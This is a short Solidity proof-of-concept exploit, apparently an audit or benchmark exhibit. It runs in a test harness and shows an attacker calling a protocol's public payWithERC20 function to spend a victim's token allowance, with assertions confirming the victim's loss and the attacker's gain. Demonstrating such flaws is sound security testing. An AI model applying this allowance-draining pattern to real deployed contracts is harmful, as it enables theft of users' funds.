// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_277_L13_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xCAFE);
        address attacker = address(0xB0B);
        uint256 amount = 1_000e18;

        // Fund victim before registering snapshots so the measured delta reflects the attack.
        mockToken.mint(victim, amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        // Normal setup: victim approves the protocol to spend its payment token.
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker spends the victim's allowance via the public Payment function.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(victim), victimBefore - amount, "victim did not lose funds");
        assertEq(mockToken.balanceOf(attacker), attackerBefore + amount, "attacker did not gain funds");
    }
}
